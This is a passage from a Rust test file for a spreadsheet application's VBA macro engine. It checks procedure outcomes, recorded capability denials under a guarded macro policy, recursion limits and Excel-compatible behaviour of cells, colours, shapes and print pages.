         Range(\"A1\").Validation.Add 7, 1, , \"=A1<$B$1\"\n Range(\"B1\").Value = 10\nEnd Sub\n\
        Public Sub Break()\n Range(\"A1\").Value = 99\n Range(\"A1\").Formula = \"=B1*2\"\n Quit\nEnd Sub\n\
        Private Sub Quit()\n End\nEnd Sub\n";
    for backend in backends() {
        let (mut session, owner) = in_a_new_book(module, backend);
        for macro_name in ["Rules", "Break"] {
            let record = owner.run_procedure(&mut session, macro_name, &[]);
            assert_eq!(record.outcome, Outcome::Success(ProcedureResult::Empty), "{macro_name}: {record:?}");
        }
        assert!(matches!(cell(&session, 1, 1), Some(calc_host::CellInput::Formula(_))));
        let sheet = session.host().sheets()[0].id();
        let at = calc_host::value::CellKey::new(sheet, 1, 1).unwrap();
        let mut typed = |text: &str| session.dispatch(calc_host::SkinIntent::EnterCell { at, text: text.into() }).accepted();
        assert!(!typed("99"));
        assert!(typed("9"));
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_runtime_error_and_a_missing_procedure_are_outcomes() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let boom = owner.run_procedure(&mut session, "Module1.Boom", &[]);
        assert!(matches!(boom.outcome, Outcome::RuntimeError { number: 11, .. }), "{boom:?}");
        let none = owner.run_procedure(&mut session, "Module1.Nope", &[]);
        assert!(matches!(none.outcome, Outcome::NotCallable(_)), "{none:?}");
        let args = owner.run_procedure(&mut session, "Module1.Add2", &[ProcedureArg::Number(1.0)]);
        assert!(matches!(args.outcome, Outcome::NotCallable(_)), "{args:?}");
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_denial_vba_catches_is_still_recorded_and_an_unmodelled_member_is_a_typed_refusal() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let denied = owner.run_procedure(&mut session, "Module1.CaughtDenial", &[]);
        assert_eq!(denied.outcome, Outcome::Success(ProcedureResult::Empty), "{denied:?}");
        assert!(
            denied.denials.iter().any(|d| d.capability == "com.activate" && d.layer == "vba-host"),
            "{denied:?}"
        );
        assert!(matches!(cell(&session, 1, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 429.0));
        let needs = owner.run_procedure(&mut session, "Module1.NeedsWindow", &[]);
        match &needs.outcome {
            Outcome::Refused { member, owner, .. } => {
                assert!(!member.is_empty() && owner.starts_with("dc-"), "{needs:?}");
            }
            other => panic!("expected a typed refusal: {other:?}"),
        }
        // Isolated: the next call's record holds nothing of the earlier denial.
        let fill = owner.run_procedure(&mut session, "Module1.Fill", &[]);
        assert!(fill.denials.is_empty(), "{fill:?}");
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn unavailable_excel_member_stays_visible_when_vba_catches_it() {
    let source = r#"
Public Function Probe() As Long
    On Error Resume Next
    Application.RegisterXLL "pa1-nonexistent.xll"
    Probe = Err.Number
End Function

Public Function Independent() As Boolean
    Independent = True
End Function
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Full, backend);
        let run = owner.run_procedure(&mut session, "Probe", &[]);
        #[cfg(not(windows))]
        assert!(matches!(
            run.outcome,
            Outcome::NotAvailableHere {
                capability: calc_host::portability::Need::Xll,
                route: Some("DNA Calc on Windows"),
                ..
            }
        ), "{run:?}");
        #[cfg(windows)]
        assert!(!matches!(run.outcome, Outcome::NotAvailableHere { .. }), "{run:?}");
        let independent = owner.run_procedure(&mut session, "Independent", &[]);
        assert_eq!(independent.outcome, Outcome::Success(ProcedureResult::Bool(true)));
    }
}

/// dc-z3zg5: a report to us names every member a run missed, also those whose error the macro hid.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_run_lists_every_missing_member_once_and_the_next_run_starts_afresh() {
    let source = r#"
Public Sub HidesTwo()
    Dim n As Long, i As Long
    On Error Resume Next
    For i = 1 To 3
        n = ActiveWorkbook.Research.Count
        n = ActiveWorkbook.Permission.Count
    Next
End Sub

Public Sub NotInExcel()
    Dim o As Object
    On Error Resume Next
    Set o = ActiveWorkbook
    o.NoSuchThing = 1
End Sub
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "HidesTwo", &[]);
        assert_eq!(run.missing, ["_Workbook.Research", "_Workbook.Permission"], "{backend:?}: {run:?}");
        let run = owner.run_procedure(&mut session, "NotInExcel", &[]);
        assert!(run.missing.is_empty(), "{backend:?}: {run:?}");
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn application_run_runs_another_procedure_nested_and_raises_excels_error_for_a_missing_macro() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let via = owner.run_procedure(&mut session, "Module1.ViaRun", &[]);
        assert_eq!(via.outcome, Outcome::Success(ProcedureResult::Empty), "{via:?}");
        assert!(matches!(cell(&session, 2, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 42.0));
        // A Sub with arguments, a String result, and a nested run-time error, on each backend.
        let sub = owner.run_procedure(&mut session, "Module1.ViaRunSub", &[]);
        assert_eq!(sub.outcome, Outcome::Success(ProcedureResult::Empty), "{sub:?}");
        assert!(matches!(cell(&session, 4, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 7.5));
        assert!(matches!(cell(&session, 5, 1), Some(calc_host::CellInput::Text(t)) if t.text().to_string_lossy() == "hello bob"));
        let caught = owner.run_procedure(&mut session, "Module1.ViaRunCaught", &[]);
        assert_eq!(caught.outcome, Outcome::Success(ProcedureResult::Empty), "{caught:?}");
        assert!(matches!(cell(&session, 6, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 11.0));
        let uncaught = owner.run_procedure(&mut session, "Module1.ViaRunUncaught", &[]);
        assert!(
            matches!(&uncaught.outcome, Outcome::RuntimeError { number: 11, .. }),
            "{uncaught:?}"
        );
        assert!(!matches!(cell(&session, 7, 1), Some(calc_host::CellInput::Number(_))), "{backend:?} {uncaught:?}");
        let missing = owner.run_procedure(&mut session, "Module1.RunMissing", &[]);
        assert_eq!(missing.outcome, Outcome::Success(ProcedureResult::Empty), "{missing:?}");
        assert!(matches!(cell(&session, 3, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 1004.0));
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dna_view_select_uses_the_live_workbook_selection_without_a_history_step() {
    let module = r#"
Public Sub ReviewCells()
    Application.Run "DnaCalc.View.Select", Application.ActiveSheet.Name & "!B2:C3"
    If Application.ActiveCell.Row <> 2 Then Err.Raise 5
    Application.Run "dnacalc.select", "D4:E5"
    If Application.ActiveCell.Column <> 4 Then Err.Raise 5
End Sub
Public Sub InvalidAddress()
    Application.Run "DnaCalc.View.Select", "'Missing sheet'!A1"
End Sub
Public Sub InvalidArgument()
    Application.Run "DnaCalc.View.Select", True
End Sub
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(module, calc_macro_security::VbaPolicy::Guarded, backend);
        let before = session.skin_history();
        let revision = session.host().revision();
        let run = owner.run_procedure(&mut session, "ReviewCells", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
        assert!(run.denials.is_empty(), "{run:?}");
        for (procedure, expected) in [("InvalidAddress", 1004), ("InvalidArgument", 13)] {
            let run = owner.run_procedure(&mut session, procedure, &[]);
            assert!(matches!(run.outcome, Outcome::RuntimeError { number, .. } if number == expected), "{run:?}");
        }
        let selected = session.selection();
        let at = selected.active.unwrap();
        assert_eq!((at.row(), at.column()), (4, 4));
        assert_eq!(selected.areas.len(), 1);
        let last = selected.areas[0].last();
        assert_eq!((last.row(), last.column()), (5, 5));
        assert_eq!(session.skin_history(), before);
        assert_eq!(session.host().revision(), revision);
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn an_omitted_optional_argument_takes_its_declared_default() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let none = owner.run_procedure(&mut session, "Module1.WithDefault", &[]);
        assert_eq!(none.outcome, Outcome::Success(ProcedureResult::Number(14.0)), "{none:?}");
        let given = owner.run_procedure(&mut session, "Module1.WithDefault", &[ProcedureArg::Number(2.0)]);
        assert_eq!(given.outcome, Outcome::Success(ProcedureResult::Number(4.0)), "{given:?}");
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn required_scalar_parameters_get_a_documented_fixture() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let entries = owner.procedures();
        let entry = |name: &str| entries.iter().find(|p| p.name == name).unwrap();
        let fixture = entry("Describe").argument_fixture().expect("four scalar parameters");
        assert_eq!(
            fixture,
            vec![
                ProcedureArg::Number(1.0),
                ProcedureArg::Text("1".into()),
                ProcedureArg::Bool(true),
                ProcedureArg::Number(1.0)
            ]
        );
        let run = owner.run_procedure(&mut session, "Module1.Describe", &fixture);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Text("1|1|True|1".into())), "{run:?}");
        let when = entry("WhenIs").argument_fixture().expect("scalar parameters");
        let run = owner.run_procedure(&mut session, "Module1.WhenIs", &when);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Number(5.0)), "{run:?}");
        assert_eq!(entry("WithDefault").argument_fixture(), Some(vec![]));
        assert_eq!(entry("TakesRange").argument_fixture(), None);
        assert_eq!(entry("TakesRest").argument_fixture(), None);
    }
}

/// A Sub that runs itself through Application.Run ends: a nested run shares the call's step budget,
/// so recursion cannot outlast it (dc-oxh8w.34; Excel itself stops at its stack limit).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn application_run_recursion_ends_within_the_calls_step_budget() {
    // As much stack as the Windows app has; a test's own thread has 2 MB.
    #[cfg(not(target_arch = "wasm32"))]
    std::thread::Builder::new().stack_size(16 << 20).spawn(endless_runs).unwrap().join().unwrap();
    #[cfg(target_arch = "wasm32")]
    endless_runs();
}

fn endless_runs() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.RunForever", &[]);
        assert!(matches!(&run.outcome, Outcome::RuntimeError { number: 28, .. }), "{backend:?} {run:?}");
    }
}

/// A macro's Chart.Export reaches the host's file output: the project's host keeps the bytes
/// and the shell takes them (dc-oxh8w.37).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_chart_export_writes_through_the_host_file_output() {
    fn stub(
        _: &calc_host::chart::ChartView,
        width: u32,
        height: u32,
        format: calc_host::chart::ExportFormat,
    ) -> Result<Vec<u8>, String> {
        Ok(format!("{format:?} {width}x{height}").into_bytes())
    }
    calc_host::chart::set_chart_exporter(stub);
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Full, backend);
        assert!(owner.take_output_files().is_empty());
        let run = owner.run_procedure(&mut session, "Module1.ExportChart", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
        assert_eq!(owner.take_output_files(), [("out.png".to_owned(), b"Png 400x267".to_vec())]);
        assert!(owner.take_output_files().is_empty(), "taking the files empties the list");
    }
}

/// A variable declared `As XlCalculation` holds a Long (Excel's enumerations are Long), so
/// assigning `Application.Calculation` to it works; `DoEvents` runs and returns.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn an_excel_enum_typed_variable_holds_a_long_and_do_events_returns() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let mode = owner.run_procedure(&mut session, "Module1.EnumVariable", &[]);
        assert_eq!(mode.outcome, Outcome::Success(ProcedureResult::Number(-4105.0)), "{mode:?}");
        let pump = owner.run_procedure(&mut session, "Module1.PumpEvents", &[]);
        assert_eq!(pump.outcome, Outcome::Success(ProcedureResult::Number(7.0)), "{pump:?}");
    }
}

/// dc-cmruz: Let of the default member of a global `Range`/`Cells` call or of a method result
/// (`Range("A4").Offset(1, 0) = 9`) writes the cell, as in Excel.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn default_member_let_of_a_range_call_writes_the_cell() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.DefaultLet", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        for (row, column, expected) in [(2, 2, 50.0), (3, 1, 7.0), (5, 1, 9.0), (6, 1, 11.0), (1, 3, 12.0)] {
            assert!(
                matches!(cell(&session, row, column), Some(calc_host::CellInput::Number(n)) if n.get() == expected),
                "{backend:?} ({row},{column}): {:?}",
                cell(&session, row, column)
            );
        }
    }
}

/// dc-cmruz: Excel enumeration members the corpus projects name resolve to the documented value
/// in a module with Option Explicit (an undefined name there is a compile error, not Empty).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn documented_excel_enumeration_members_compile_under_option_explicit() {
    let names: &[(&str, f64)] = &[
        ("xlTopToBottom", 1.0),
        ("xlLeftToRight", 2.0),
        ("xlDownThenOver", 1.0),
        ("xlOverThenDown", 2.0),
        ("xlDiagonalDown", 5.0),
        ("xlDiagonalUp", 6.0),
        ("xlUnderlineStyleNone", -4142.0),
        ("xlUnderlineStyleSingle", 2.0),
        ("xlThemeColorDark1", 1.0),
        ("xlThemeColorAccent1", 5.0),
        ("xlThemeColorAccent6", 10.0),
        ("xlCellTypeAllValidation", -4174.0),
        ("xlCellTypeSameValidation", -4175.0),
        ("xlCellTypeAllFormatConditions", -4172.0),
        ("xlLinkTypeExcelLinks", 1.0),
        ("xlSortNormal", 0.0),
        ("xlValidAlertStop", 1.0),
        ("xlValidateList", 3.0),
        ("xlBetween", 1.0),
        ("xlEqual", 3.0),
        ("xlTextQualifierDoubleQuote", 1.0),
        ("xlSkipColumn", 9.0),
        ("xlInsertDeleteCells", 1.0),
        ("xlOverwriteCells", 0.0),
        ("xlWindows", 2.0),
        ("xlDialogSaveAs", 5.0),
        ("xlPrintNoComments", -4142.0),
        ("xlSum", -4157.0),
        ("xlDataField", 4.0),
        ("xlCSVUTF8", 62.0),
        ("xlTypePDF", 0.0),
    ];
    let mut source = String::from("Option Explicit\n");
    for (i, (name, _)) in names.iter().enumerate() {
        source += &format!("Public Function C{i}() As Double\n C{i} = {name}\nEnd Function\n");
    }
    for backend in backends() {
        let bytes = vba_project::replace_sources(
            LOCAL,
            &[("Module1", &source), ("PrivateModule", "Option Private Module\n"), ("Sheet1", ""), ("ThisWorkbook", "")],
        );
        let session = opened(&bytes);
        let grant = calc_host_vba::ProjectGrant::trust_all("test", calc_macro_security::VbaPolicy::Guarded);
        let prepared = calc_host_vba::prepare_file_project_with_events(&calc_host_vba::Placement::thread_default(), &grant, session.host(), "cmd.xlsm", 1_000_000, Some(backend), false);
        let owner = match prepared {
            Ok(Some(owner)) => owner,
            other => panic!("{backend:?}: {:?}", other.err()),
        };
        let mut session = session;
        owner.clone().install(&mut session);
        for (i, (name, expected)) in names.iter().enumerate() {
            let run = owner.run_procedure(&mut session, &format!("Module1.C{i}"), &[]);
            assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Number(*expected)), "{backend:?} {name}");
        }
    }
}

const APP_FUNCTIONS: &str = "\
Public Sub Funcs()
 Range(\"C1\").Value2 = 4
 Range(\"C2\").Value2 = \"x\"
 Range(\"A1\").Value2 = Application.Match(5, Array(3, 5, 7), 0)
 Range(\"A2\").Value2 = Application.CountA(Range(\"C1:C3\"))
 Range(\"A3\").Value2 = Application.CountIf(Range(\"C1:C3\"), \">1\")
 Range(\"A4\").Value2 = Application.Transpose(Array(8, 9))(2, 1)
 Range(\"A5\").Value2 = IIf(IsError(Application.Match(9, Array(3, 5), 0)), 1, 0)
End Sub
";

/// dc-711ye: Excel's Application answers the worksheet-function names (Application.Match,
/// CountA, CountIf, Transpose) that its type library does not declare; they compile and calculate.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_711ye__application_answers_worksheet_function_names() {
    for backend in backends() {
        let (mut session, owner) = project_with(APP_FUNCTIONS, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Funcs", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        for (row, expected) in [(1, 2.0), (2, 2.0), (3, 1.0), (4, 9.0), (5, 1.0)] {
            assert!(
                matches!(cell(&session, row, 1), Some(calc_host::CellInput::Number(n)) if n.get() == expected),
                "{backend:?} A{row}: {:?}",
                cell(&session, row, 1)
            );
        }
    }
}

/// Null empties a cell, whatever member writes it (Excel 16.0.20729, 28 Dec 2026: form-types Q13). Public workbooks write
/// the Value of a list box without a choice.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn null_empties_a_cell() {
    let source = "\
Public Sub Probe()
    Dim s As String
    Range(\"A1:A3\").Value = 5
    Range(\"A1\").Value = Null: Range(\"A2\").Value2 = Null: Range(\"A3\").Formula = Null
    Range(\"A4:B4\").Value = Array(1, Null)
    s = TypeName(Range(\"A1\").Value) & TypeName(Range(\"A2\").Value) & TypeName(Range(\"A3\").Value) & TypeName(Range(\"B4\").Value)
    Range(\"C1\").Value = s & Range(\"A4\").Value
End Sub
";
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 3) else { panic!("{:?}", cell(&session, 1, 3)) };
        assert_eq!(text.text().to_string_lossy(), "EmptyEmptyEmptyEmpty1", "{backend:?}");
    }
}

/// Several shapes go to the front or the back together and keep their order among each other, whatever order they were
/// named in.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn several_shapes_change_their_place_in_the_pile_together() {
    let source = "\
Private Function Pile() As String
    Dim s As Shape
    For Each s In ActiveSheet.Shapes: Pile = Pile & s.Name: Next
    Pile = Pile & \" \"
End Function
Public Sub Probe()
    Dim i As Long, r As String
    For i = 1 To 5
        ActiveSheet.Shapes.AddShape(1, 10 * i, 10, 20, 20).Name = Mid(\"abcde\", i, 1)
    Next
    ActiveSheet.Shapes.Range(Array(\"d\", \"b\")).ZOrder 0: r = r & Pile()
    ActiveSheet.Shapes.Range(Array(\"d\", \"b\")).ZOrder 1: r = r & Pile()
    ActiveSheet.Shapes.Range(Array(\"d\", \"b\")).ZOrder 2: r = r & Pile()
    ActiveSheet.Shapes.Range(Array(\"d\", \"b\")).ZOrder 3: r = r & Pile()
    Range(\"C1\").Value = r
End Sub
";
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 3) else { panic!("{:?}", cell(&session, 1, 3)) };
        assert_eq!(text.text().to_string_lossy(), "acebd bdace abdce bdace ", "{backend:?}");
    }
}

/// Several public workbooks have all their cells or columns white. That adds no pages: they print what they hold.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn formats_of_whole_columns_and_rows_add_no_pages() {
    let source = "\
Public Sub Probe()
    Range(\"B100\").Value = 1
    Cells.Interior.Color = vbWhite
    Rows(900).Font.Bold = True
    Range(\"C1\").Value = \"breaks \" & ActiveSheet.HPageBreaks.Count & \" \" & ActiveSheet.VPageBreaks.Count & \" \" & ActiveSheet.PageSetup.Pages.Count
End Sub
";
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 3) else { panic!("{:?}", cell(&session, 1, 3)) };
        assert_eq!(text.text().to_string_lossy(), "breaks 2 0 3", "{backend:?}");
    }
}

/// What of a sheet that holds one value at B3 adds printed pages: 24 formats, notes and rules, with Excel's answers of
/// 28 December 2026 (16.0.20729). The questions are a module that writes them to a file; here a cell takes them.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_format_adds_the_pages_that_it_adds_in_excel() {
    let source = include_str!("fixtures/print-extent/PrintExtent.bas")
        .replace("Attribute VB_Name = \"PrintExtent\"", "")
        .replace("Workbooks.Add(xlWBATWorksheet)", "ThisWorkbook")
        .replace("B.Close False", "");
    let (questions, _) = source.split_once("Dim F As Integer").unwrap();
    let (_, cases) = source.split_once("Private Sub Prepare").unwrap();
    let source = format!("{questions}ThisWorkbook.Worksheets(1).Range(\"A1\").Value = Out\nEnd Sub\nPrivate Sub Prepare{cases}");
    let (mut session, owner) = project_with(&source, calc_macro_security::VbaPolicy::Guarded, backends()[0]);
    let run = owner.run_procedure(&mut session, "Module1.Main", &[]);
    assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
    let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 1) else { panic!("no answer") };
    let own = text.text().to_string_lossy();
    let breaks = |text: &str| -> Vec<String> {
        // The last field is the used range, which has a test of its own.
        text.lines().filter(|line| !line.is_empty()).map(|line| line.trim_end().rsplit_once('\t').unwrap().0.to_owned()).collect()
    };
    assert_eq!(breaks(&own), breaks(include_str!("fixtures/print-extent/excel.tsv")));
}

/// What a fill, a font, borders and a tab take as a color: numbers, texts, True, and numbers outside the range, with
/// Excel's 84 answers of 28 December 2026 (16.0.20729).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn colors_take_what_they_take_in_excel() {
    let source = include_str!("fixtures/colors/Colors.bas").replace("Workbooks.Add(xlWBATWorksheet)", "ThisWorkbook").replace("B.Close False", "");
    let (questions, _) = source.split_once("Dim F As Integer").unwrap();
    let source = format!("{questions}ThisWorkbook.Worksheets(1).Range(\"A1\").Value = Out\nEnd Sub\n");
    let (mut session, owner) = project_with(&source, calc_macro_security::VbaPolicy::Guarded, backends()[0]);
    let run = owner.run_procedure(&mut session, "Module1.AskColors", &[]);
    assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
    let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 1) else { panic!("no answer") };
    let own = text.text().to_string_lossy().replace("\r\n", "\n");
    let wrong: Vec<_> = own.lines().zip(include_str!("fixtures/colors/excel.tsv").lines()).filter(|(own, excel)| own != excel).collect();
    assert!(wrong.is_empty() && own.lines().count() == 84, "ours, then Excel's: {wrong:#?}");
}

/// An index of none or -1 takes the lines of all borders of a range away and changes nothing on one of them; 0 and
/// automatic draw them where there are none: Excel's 24 answers of 28 December 2026 (16.0.20729).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn an_index_of_none_takes_the_lines_of_all_borders_together() {
    let source = include_str!("fixtures/colors/BorderLines.bas")
        .replace("Workbooks.Add(xlWBATWorksheet)", "ThisWorkbook")
        .replace("    F = FreeFile: Open ThisWorkbook.Path & \"\\border-lines.tsv\" For Output As #F\n", "")
        .replace("    Close #F\n    B.Close False\n", "    S.Cells.Clear: S.Range(\"A1\").Value = Out\n")
        .replace("Print #F, ", "Out = Out & vbLf & ")
        .replace("F As Integer", "Out As String");
    let (mut session, owner) = project_with(&source, calc_macro_security::VbaPolicy::Guarded, backends()[0]);
    let run = owner.run_procedure(&mut session, "Module1.AskBorderLines", &[]);
    assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
    let Some(calc_host::CellInput::Text(text)) = cell(&session, 1, 1) else { panic!("no answer") };
    let own = text.text().to_string_lossy();
    let wrong: Vec<_> = own.trim().lines().zip(include_str!("fixtures/colors/border-lines.tsv").lines()).filter(|(own, excel)| own != excel).collect();
    assert!(wrong.is_empty() && own.trim().lines().count() == 24, "ours, then Excel's: {wrong:#?}");
}

/// Microsoft documents inclusive integer bounds and a Double result for WorksheetFunction.RandBetween.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn worksheet_randbetween_draws_in_a_guarded_command() {
    let source = "\
Public Sub Probe()
    Dim row As Long, value As Double, first As Double, changed As Boolean
    first = WorksheetFunction.RandBetween(0, 255)
    For row = 1 To 6
        value = WorksheetFunction.RandBetween(0, 255)
        If value <> first Then changed = True
        Cells(row, 1).Value2 = value
    Next row
    Cells(1, 2).Value2 = IIf(changed, 1, 0)
    Cells(2, 2).Value2 = WorksheetFunction.RandBetween(42, 42)
End Sub
";
    for backend in backends() {
        let (mut session, owner) =
            project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        session.set_random_seed(17);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        for row in 1..=6 {
            assert!(matches!(
                cell(&session, row, 1),
                Some(calc_host::CellInput::Number(n))
                    if (0.0..=255.0).contains(&n.get()) && n.get().fract() == 0.0
            ));
        }
        for (row, expected) in [(1, 1.0), (2, 42.0)] {
            assert!(matches!(
                cell(&session, row, 2), Some(calc_host::CellInput::Number(n)) if n.get() == expected
            ));
        }
    }
}

const EXCEL_ANSWERS: &str = "\
Public Sub Probe()
 Dim x As Variant
 Dim a() As Long
 x = Application.Match(9, Array(3, 5), 0)
 Range(\"A1\").Value2 = TypeName(x) & \"|\" & CStr(x)
 On Error Resume Next
 Range(\"A2\").Value2 = CStr(Application.WorksheetFunction.Match(9, Array(3, 5), 0))
 Range(\"A3\").Value2 = CStr(Err.Number) & \"|\" & Err.Description
 On Error GoTo 0
 ReDim a(1 To 2) As Long
 a(1) = 7
 ReDim Preserve a(1 To 3) As Long
 Range(\"A4\").Value2 = CStr(a(1)) & \"|\" & CStr(UBound(a))
End Sub
";

/// dc-711ye (ww22, Excel 16.0.20625): Application.Match that misses returns Error 2042; WorksheetFunction.Match that
/// misses raises 1004 "Unable to get the Match property of the WorksheetFunction class"; `ReDim a(..) As Long` on an
/// existing array compiles and keeps the values (Preserve).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_711ye__excel_answers_for_a_missed_match_and_redim_as() {
    for backend in backends() {
        let (mut session, owner) = project_with(EXCEL_ANSWERS, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        let text = |row| match cell(&session, row, 1) {
            Some(calc_host::CellInput::Text(t)) => t.text().to_string_lossy(),
            other => format!("{other:?}"),
        };
        assert_eq!(text(1), "Error|Error 2042", "{backend:?}");
        assert_eq!(text(3), "1004|Unable to get the Match property of the WorksheetFunction class", "{backend:?}");
        assert_eq!(text(4), "7|3", "{backend:?}");
    }
}

/// dc-711ye (ww22): `Dim Name As Integer` / `Dim Error As Integer` style locals compile and run (Excel returned 42); `Me`
/// in a standard module is a compile error ("Invalid use of Me keyword"), not a run-time failure.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_711ye__a_local_may_be_called_name() {
    for backend in backends() {
        let module = "Public Sub Probe()\n Dim Name As Integer\n Name = 42\n Range(\"A1\").Value2 = Name\nEnd Sub\n";
        let (mut session, owner) = project_with(module, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {run:?}");
        assert!(matches!(cell(&session, 1, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 42.0), "{backend:?}");
    }
}
